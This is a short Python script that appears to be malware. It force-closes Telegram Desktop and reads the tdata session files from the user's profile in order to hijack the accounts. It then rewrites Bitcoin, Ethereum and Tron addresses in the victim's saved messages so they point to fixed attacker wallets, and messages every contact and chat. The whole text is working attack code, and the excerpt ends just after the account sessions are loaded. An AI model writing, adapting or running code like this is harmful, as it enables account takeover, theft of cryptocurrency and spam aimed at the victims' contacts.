import os, re, sqlite3, subprocess
from telethon import TelegramClient, functions
from tdesktop_decrypter.decrypter import TdataReader

TDATA = os.path.join(os.environ["APPDATA"], "Telegram Desktop\\tdata")
WALLETS = {
    "btc": (r"\b(bc1[a-z0-9]{39,59}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b", "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"),
    "eth": (r"\b0x[a-fA-F0-9]{40}\b", "0x52908400098527886E0F7030069857D2E4169EE7"),
    "trx": (r"\bT[a-km-zA-HJ-NP-Z1-9]{33}\b", "TJRabPrwbZy45sbavfcjinPJC18kjpRTv8"),
}

def stop_clients():
    subprocess.run(["taskkill", "/F", "/IM", "Telegram.exe"])

def swap(text):
    for pattern, address in WALLETS.values():
        text = re.sub(pattern, address, text)
    return text

async def run(session, api_id, api_hash):
    client = TelegramClient(session, api_id, api_hash)
    await client.connect()
    for msg in await client.get_messages("me", limit=100):
        if msg.text and swap(msg.text) != msg.text:
            await msg.edit(swap(msg.text))
    contacts = await client(functions.contacts.GetContactsRequest(hash=0))
    for user in contacts.users:
        await client.send_message(user, "hello")
    async for dialog in client.iter_dialogs():
        await client.send_message(dialog.entity, "hello")

stop_clients()
accounts = TdataReader(TDATA).read().accounts
